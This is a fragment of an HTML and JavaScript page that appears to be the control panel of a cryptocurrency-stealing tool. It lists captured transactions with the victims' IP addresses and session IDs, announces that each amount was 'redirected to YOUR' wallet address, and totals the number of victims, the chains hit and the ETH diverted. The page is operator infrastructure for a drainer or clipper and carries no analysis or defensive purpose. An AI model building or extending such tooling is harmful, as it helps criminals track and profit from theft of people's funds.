                        </div>
                        <div style="color: #999; font-size: 12px; margin-top: 10px;">
                            🕐 ${timestamp}<br>
                            🌍 IP: ${tx.ip || 'Unknown'}<br>
                            🎯 Session: ${tx.session_id ? tx.session_id.substring(0, 20) + '...' : 'Unknown'}
                        </div>
                        <div style="background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 12px; border-radius: 8px; margin-top: 15px; text-align: center; font-weight: bold;">
                            💰 ${formattedValue} redirected to YOUR ${chainDetected} address!
                        </div>
                    </div>
                `;
            }).join('');
        }
        function updateTransactionsStats(transactions) {
            const totalCount = transactions.length;
            const chains = new Set(transactions.map(tx => tx.chain_detected || 'Ethereum/EVM'));
            const uniqueChains = chains.size;
            const uniqueSources = new Set(transactions.map(tx => tx.user)).size;
            let totalValue = 0;
            transactions.forEach(tx => {
                try {
                    if (tx.value && tx.value !== '0' && tx.value !== '0x0') {
                        const ethValue = parseInt(tx.value, 16) / 1e18;
                        totalValue += ethValue;
                    }
                } catch (e) {
                }
            });
            document.getElementById('detailTxTotal').textContent = totalCount;
            document.getElementById('detailTxChains').textContent = uniqueChains;
            document.getElementById('detailTxSources').textContent = uniqueSources;
            document.getElementById('detailTxValue').textContent = totalValue.toFixed(4);
        }
    </script>
</body>
</html>
